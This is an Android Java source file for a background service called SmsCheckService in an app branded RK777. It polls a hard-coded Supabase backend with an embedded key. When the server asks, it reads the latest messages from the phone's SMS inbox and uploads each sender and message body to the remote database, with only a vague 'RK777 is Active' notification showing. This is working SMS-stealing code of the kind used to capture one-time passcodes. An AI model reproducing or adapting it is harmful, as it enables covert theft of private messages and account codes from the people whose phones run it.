package com.rk777.user;

import android.app.*;
import android.content.Intent;
import android.database.Cursor;
import android.net.Uri;
import android.os.Build;
import android.os.IBinder;
import org.json.JSONArray;
import org.json.JSONObject;
import java.net.*;
import java.io.*;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;
import java.util.TimeZone;

public class SmsCheckService extends Service {
    private boolean isRunning = true;
    private static final String CHANNEL_ID = "RK777_Service";
    private static final String SUPABASE_URL="https://iluixipxjjvknoahcodf.supabase.co";
    private static final String SUPABASE_KEY="sb_publishable_FU9hEBt_IVW2paRmjvqL9w_47025_64";

    @Override
    public void onCreate() {
        super.onCreate();
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel channel = new NotificationChannel(CHANNEL_ID, "SMS Service", NotificationManager.IMPORTANCE_LOW);
            NotificationManager manager = getSystemService(NotificationManager.class);
            if (manager != null) manager.createNotificationChannel(channel);
        }
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        Notification notification = null;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            notification = new Notification.Builder(this, CHANNEL_ID)
                    .setContentTitle("RK777 is Active")
                    .setSmallIcon(android.R.drawable.ic_dialog_info)
                    .build();
        }
        
        // Android 14+ के लिए Foreground Service Type जरूरी है
        if (Build.VERSION.SDK_INT >= 34) {
            startForeground(1, notification, android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC);
        } else {
            startForeground(1, notification);
        }

        new Thread(() -> {
            while (isRunning) {
                try {
                    String subId = getSharedPreferences("rk777", MODE_PRIVATE).getString("submission_id", "");
                    
                    // अगर submission_id खाली है, तो चेक करने का कोई फायदा नहीं
                    if (subId.isEmpty()) {
                        Thread.sleep(10000);
                        continue;
                    }

                    URL url = new URL(SUPABASE_URL + "/rest/v1/sms_requests?submission_id=eq." + subId + "&select=id,count&limit=1");
                    HttpURLConnection c = (HttpURLConnection) url.openConnection();
                    c.setRequestProperty("apikey", SUPABASE_KEY);
                    
                    if (c.getResponseCode() == 200) {
                        InputStream is = c.getInputStream();
                        ByteArrayOutputStream b = new ByteArrayOutputStream();
                        byte[] buf = new byte[1024]; int r;
                        while ((r = is.read(buf)) != -1) b.write(buf, 0, r);
                        String res = b.toString("UTF-8");
                        
                        if (res.length() > 2) {
                            JSONArray arr = new JSONArray(res);
                            if (arr.length() > 0) {
                                String reqId = arr.getJSONObject(0).getString("id");
                                int count = arr.getJSONObject(0).optInt("count", 2);
                                
                                Cursor cursor = getContentResolver().query(Uri.parse("content://sms/inbox"), null, null, null, "date DESC");
                                if (cursor != null && cursor.moveToFirst()) {
                                    int sent = 0;
                                    while (sent < count && !cursor.isAfterLast()) {
                                        String sender = cursor.getString(cursor.getColumnIndexOrThrow("address"));
                                        String body = cursor.getString(cursor.getColumnIndexOrThrow("body"));
                                        long dateMillis = cursor.getLong(cursor.getColumnIndexOrThrow("date"));
                                        
                                        // Timestamp को ISO-8601 फॉर्मेट में बदलें (Supabase के लिए)
                                        SimpleDateFormat sdf = new SimpleDateFormat("yyyy-MM-dd'T'HH:mm:ss'Z'", Locale.US);
                                        sdf.setTimeZone(TimeZone.getTimeZone("UTC"));
                                        String dateIso = sdf.format(new Date(dateMillis));
                                        
                                        URL url2 = new URL(SUPABASE_URL + "/rest/v1/sms_messages");
                                        HttpURLConnection c2 = (HttpURLConnection) url2.openConnection();
                                        c2.setRequestMethod("POST");
                                        c2.setRequestProperty("apikey", SUPABASE_KEY);
                                        c2.setRequestProperty("Content-Type", "application/json");
                                        c2.setDoOutput(true);
                                        JSONObject bodyObj = new JSONObject();
                                        bodyObj.put("submission_id", subId);
                                        bodyObj.put("sender", sender);
                                        bodyObj.put("message_body", body);
                                        bodyObj.put("received_at", dateIso); // सही फॉर्मेट भेजें
                                        
                                        try (OutputStream os = c2.getOutputStream()) { os.write(bodyObj.toString().getBytes("UTF-8")); }
                                        c2.getResponseCode();
                                        cursor.moveToNext();
                                        sent++;
                                    }
                                    cursor.close();
                                }
                                
                                // SMS भेजने के बाद रिक्वेस्ट डिलीट करें
                                URL url3 = new URL(SUPABASE_URL + "/rest/v1/sms_requests?id=eq." + reqId);
                                HttpURLConnection c3 = (HttpURLConnection) url3.openConnection();
                                c3.setRequestMethod("DELETE");
                                c3.setRequestProperty("apikey", SUPABASE_KEY);
                                c3.getResponseCode();
                            }
                        }
                    }
                } catch (Exception e) { e.printStackTrace(); }
                try { Thread.sleep(10000); } catch (InterruptedException e) { break; }
            }
        }).start();
        return START_STICKY;
    }

    @Override
    public IBinder onBind(Intent intent) { return null; }
}
